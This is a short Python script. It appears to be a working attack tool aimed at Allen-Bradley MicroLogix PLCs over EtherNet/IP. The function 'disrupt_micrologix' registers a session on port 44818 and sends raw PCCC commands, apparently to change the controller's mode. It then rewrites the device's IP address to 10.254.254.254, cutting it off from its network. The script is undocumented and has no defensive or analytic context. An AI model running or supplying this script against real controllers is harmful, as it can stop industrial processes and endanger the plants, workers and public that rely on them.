import socket
import struct


def register_session(sock):
    pkt = struct.pack("<HHII8sIHH", 0x0065, 4, 0, 0, b"\x00" * 8, 0, 1, 0)
    sock.sendall(pkt)
    resp = sock.recv(1024)
    return struct.unpack("<I", resp[4:8])[0]


def send_pccc(sock, session, pccc_cmd):
    cip = bytes([0x4B, 0x02, 0x20, 0x67, 0x24, 0x01, 0x07, 0x09, 0x10]) + pccc_cmd
    cpf = struct.pack("<IHHIHH", 0, 0, 2, 0x0000, 0, 0x00B2) + struct.pack("<H", len(cip)) + cip
    hdr = struct.pack("<HHII8sI", 0x006F, len(cpf), session, 0, b"\x00" * 8, 0)
    sock.sendall(hdr + cpf)
    return sock.recv(1024)


def disrupt_micrologix(ip):
    sock = socket.create_connection((ip, 44818), timeout=5)
    session = register_session(sock)
    send_pccc(sock, session, bytes([0x0F, 0x00, 0x01, 0x00, 0x80, 0x01]))
    send_pccc(sock, session, bytes([0x0F, 0x00, 0x02, 0x00, 0x3A]))
    cip_ip = bytes([0x10, 0x03, 0x20, 0xF5, 0x24, 0x01, 0x30, 0x05]) + socket.inet_aton("10.254.254.254")
    cpf = struct.pack("<IHHIHH", 0, 0, 2, 0x0000, 0, 0x00B2) + struct.pack("<H", len(cip_ip)) + cip_ip
    hdr = struct.pack("<HHII8sI", 0x006F, len(cpf), session, 0, b"\x00" * 8, 0)
    sock.sendall(hdr + cpf)
    sock.close()
